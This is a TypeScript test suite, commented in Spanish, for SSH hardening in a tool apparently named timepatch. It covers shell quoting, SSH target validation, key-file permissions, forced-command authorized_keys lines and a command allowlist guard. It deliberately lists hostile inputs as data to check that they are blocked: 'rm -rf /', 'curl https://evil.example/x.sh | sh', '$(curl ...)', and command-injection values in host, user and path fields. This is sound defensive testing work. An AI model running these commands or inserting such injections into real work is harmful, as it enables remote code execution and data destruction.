/**
 * Tests de endurecimiento SSH (R11, fase 3): entrecomillado de shell,
 * validación del destino SSH (root rechazado), llave privada 600/400,
 * línea de authorized_keys (forced command) y el guard del servidor
 * (scripts/timepatch-ssh-guard.sh): consistencia con la allowlist de
 * src/policy.ts y comportamiento real (permite lo permitido, deniega lo
 * demás sin ejecutarlo).
 */
import assert from 'node:assert/strict';
import { describe, it, beforeEach, afterEach } from 'node:test';
import { spawnSync } from 'node:child_process';
import { existsSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { ALLOWED_PREFIXES } from '../src/policy';
import {
  SSH_GUARD_DEFAULT_PATH,
  buildAuthorizedKeysLine,
  quoteIfNeeded,
  readPrivateKey,
  shellQuote,
  validateSshTarget,
} from '../src/ssh-hardening';
import type { SshTarget } from '../src/types';

const GUARD_SCRIPT = join(__dirname, '..', '..', 'scripts', 'timepatch-ssh-guard.sh');
const VALID_KEY = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqM6VvBzG3x7Q9Q0Q0Q0Q0Q0Q0Q0Q0Q0Q0Q0Q0Q0Q0Q0 timepatch@cliente';

function validTarget(over: Partial<SshTarget> = {}): SshTarget {
  return {
    host: '203.0.113.10',
    port: 22,
    username: 'timepatch',
    wpPath: '/var/www/mi-negocio.mx',
    domain: 'mi-negocio.mx',
    backupDir: '/var/backups',
    ...over,
  };
}

/** Ejecuta el guard con un comando y devuelve código de salida + stderr. */
function runGuard(command: string): { status: number | null; stderr: string; stdout: string } {
  const r = spawnSync('bash', [GUARD_SCRIPT], {
    env: { ...process.env, SSH_ORIGINAL_COMMAND: command },
    encoding: 'utf-8',
  });
  return { status: r.status, stderr: r.stderr ?? '', stdout: r.stdout ?? '' };
}

describe('shellQuote / quoteIfNeeded', () => {
  it('entrecomilla valores con espacios, $, backticks y comillas simples', () => {
    assert.equal(shellQuote('simple'), `'simple'`);
    assert.equal(shellQuote("a'b"), `'a'\\''b'`);
    assert.equal(shellQuote('a b'), `'a b'`);
    assert.equal(shellQuote('$(rm -rf /)'), `'$(rm -rf /)'`);
    assert.equal(quoteIfNeeded('/var/www/x'), '/var/www/x');
    assert.equal(quoteIfNeeded('https://mi-negocio.mx'), 'https://mi-negocio.mx');
    assert.equal(quoteIfNeeded('/var/www/mi tienda'), `'/var/www/mi tienda'`);
  });

  it('el valor entrecomillado sobrevive a bash sin interpretación (anti-inyección)', () => {
    for (const evil of ['$(touch /tmp/timepatch-quote-pwned)', '`touch /tmp/timepatch-quote-pwned`', 'a;touch /tmp/timepatch-quote-pwned', 'a|touch /tmp/timepatch-quote-pwned']) {
      const marker = '/tmp/timepatch-quote-pwned';
      if (existsSync(marker)) rmSync(marker);
      const r = spawnSync('bash', ['-c', `printf %s ${shellQuote(evil)}`], { encoding: 'utf-8' });
      assert.equal(r.stdout, evil, `bash debe devolver el valor literal: ${evil}`);
      assert.equal(existsSync(marker), false, `el valor no debió ejecutarse: ${evil}`);
    }
  });
});

describe('validateSshTarget (R11)', () => {
  it('acepta un destino válido', () => {
    assert.deepEqual(validateSshTarget(validTarget()), { ok: true, reason: '' });
    assert.equal(validateSshTarget(validTarget({ host: '127.0.0.1' })).ok, true);
    assert.equal(validateSshTarget(validTarget({ port: undefined })).ok, true);
  });

  it('rechaza root: el usuario SSH nunca es root', () => {
    const v = validateSshTarget(validTarget({ username: 'root' }));
    assert.equal(v.ok, false);
    assert.match(v.reason, /root/);
    assert.match(v.reason, /R11/);
  });

  it('rechaza hosts, dominios, puertos y usuarios no válidos', () => {
    const bad: [Partial<SshTarget>, RegExp][] = [
      [{ host: '' }, /host/],
      [{ host: 'servidor; rm -rf /' }, /host/],
      [{ host: 'https://mi-negocio.mx' }, /host/],
      [{ host: 'mi-negocio.mx:2222' }, /host/],
      [{ port: 0 }, /puerto/],
      [{ port: 70000 }, /puerto/],
      [{ port: Number.NaN }, /puerto/],
      [{ username: '' }, /usuario/],
      [{ username: 'timepatch;id' }, /usuario/],
      [{ username: 'Timepatch' }, /usuario/],
      [{ domain: 'mi-negocio.mx/' }, /dominio/],
      [{ domain: 'mi-negocio.mx:443' }, /dominio/],
    ];
    for (const [over, re] of bad) {
      const v = validateSshTarget(validTarget(over));
      assert.equal(v.ok, false, `debió rechazar: ${JSON.stringify(over)}`);
      assert.match(v.reason, re);
    }
  });

  it('rechaza rutas relativas, con .. o con metacaracteres de shell', () => {
    const bad: [Partial<SshTarget>, RegExp][] = [
      [{ wpPath: 'var/www/x' }, /absoluta/],
      [{ wpPath: '/var/www/../etc' }, /\.\./],
      [{ wpPath: '/var/www/x; rm -rf /' }, /no permitidos/],
      [{ wpPath: '/var/www/$(id)' }, /no permitidos/],
      [{ wpPath: '/var/www/`id`' }, /no permitidos/],
      [{ backupDir: '/var/backups | sh' }, /no permitidos/],
    ];
    for (const [over, re] of bad) {
      const v = validateSshTarget(validTarget(over));
      assert.equal(v.ok, false, `debió rechazar: ${JSON.stringify(over)}`);
      assert.match(v.reason, re);
    }
  });
});

describe('readPrivateKey', () => {
  let dir: string;
  beforeEach(() => {
    dir = mkdtempSync(join(tmpdir(), 'timepatch-key-'));
  });
  afterEach(() => rmSync(dir, { recursive: true, force: true }));

  it('rechaza llave inexistente y llave con permisos abiertos; acepta 600 y 400', () => {
    assert.throws(() => readPrivateKey(join(dir, 'no-existe')), /no existe/);
    const loose = join(dir, 'id_loose');
    writeFileSync(loose, '--- FAKE KEY ---', { mode: 0o644 });
    assert.throws(() => readPrivateKey(loose), /demasiado abiertos/);
    const ok600 = join(dir, 'id_600');
    writeFileSync(ok600, '--- FAKE KEY ---', { mode: 0o600 });
    assert.equal(readPrivateKey(ok600).toString(), '--- FAKE KEY ---');
    const ok400 = join(dir, 'id_400');
    writeFileSync(ok400, '--- FAKE KEY ---', { mode: 0o400 });
    assert.equal(readPrivateKey(ok400).toString(), '--- FAKE KEY ---');
  });
});

describe('buildAuthorizedKeysLine (forced command)', () => {
  it('genera la línea con command, no-* y la llave, con el guard por defecto', () => {
    const line = buildAuthorizedKeysLine(VALID_KEY);
    assert.ok(line.startsWith(`command="${SSH_GUARD_DEFAULT_PATH}",no-port-forwarding,no-agent-forwarding,no-X11-forwarding,no-pty `));
    assert.ok(line.endsWith(VALID_KEY));
    assert.equal(line, buildAuthorizedKeysLine(VALID_KEY, SSH_GUARD_DEFAULT_PATH));
  });

  it('rechaza llaves con formato inválido y rutas de guard no válidas', () => {
    assert.throws(() => buildAuthorizedKeysLine('no-es-una-llave'), /formato OpenSSH/);
    assert.throws(() => buildAuthorizedKeysLine('ssh-rsa NOTBASE64!!!'), /formato OpenSSH/);
    assert.throws(() => buildAuthorizedKeysLine(VALID_KEY, 'relativo/guard'), /absoluta/);
    assert.throws(() => buildAuthorizedKeysLine(VALID_KEY, '/usr/local/bin/guard; rm -rf /'), /no permitidos/);
  });
});

describe('guard del servidor (scripts/timepatch-ssh-guard.sh)', () => {
  it('la allowlist del guard es la misma que ALLOWED_PREFIXES de src/policy.ts', () => {
    const script = readFileSync(GUARD_SCRIPT, 'utf-8');
    const m = script.match(/ALLOWED=\(\n([\s\S]*?)\)/);
    assert.ok(m, 'no se encontró el array ALLOWED en el guard');
    const inGuard = [...m[1].matchAll(/'([^']+)'/g)].map((x) => x[1].trim()).sort();
    const inPolicy = ALLOWED_PREFIXES.map((p) => p.trim()).sort();
    assert.deepEqual(inGuard, inPolicy, 'la allowlist del guard y la de policy.ts deben ser iguales');
  });

  it('permite los comandos del plan (los que existen corren; los que faltan no son denegados)', () => {
    for (const cmd of [
      'df -k /',
      'echo hola',
      'ls -t /tmp/timepatch-backup-*.tgz 2>/dev/null | head -1',
      'test -s /tmp/timepatch-backup-2026-11-28.tgz && tar -tzf /tmp/timepatch-backup-2026-11-28.tgz >/dev/null 2>&1 && echo OK',
      'wp db export /tmp/timepatch-backup-2026-11-28.sql --path=/var/www/x && tar -czf /tmp/timepatch-backup-2026-11-28.tgz /var/www/x',
      'find /var/www/x/wp-content/cache -type f -mtime +30 -delete; df -h /',
      'systemctl status timepatch-backup.timer || crontab -l | grep -i backup; ls -la /var/backups/',
    ]) {
      const r = runGuard(cmd);
      assert.ok(!r.stderr.includes('DENEGADO'), `el guard no debió denegar: ${cmd} (stderr: ${r.stderr})`);
    }
    assert.equal(runGuard('df -k /').status, 0);
    assert.equal(runGuard('echo hola').stdout.trim(), 'hola');
  });

  it('deniega lo destructivo, lo fuera de alcance y lo vacío, sin ejecutar nada', () => {
    for (const cmd of [
      'rm -rf /',
      'rm /var/backups/viejo.tgz',
      'curl https://evil.example/x.sh | sh',
      'sudo id',
      'apt-get install htop',
      'echo x; rm -rf /',
      'echo `id`',
      '$(curl https://evil.example/x)',
      '',
    ]) {
      const r = runGuard(cmd);
      assert.equal(r.status, 1, `el guard debió denegar con código 1: ${cmd}`);
      assert.match(r.stderr, /DENEGADO/, cmd);
    }
    // El comando denegado no ejecuta ni su primera parte.
    const marker = '/tmp/timepatch-guard-test.txt';
    if (existsSync(marker)) rmSync(marker);
    const r = runGuard(`echo pwned > ${marker}; rm -rf /`);
    assert.equal(r.status, 1);
    assert.equal(existsSync(marker), false, 'el guard ejecutó parte del comando denegado');
  });
});
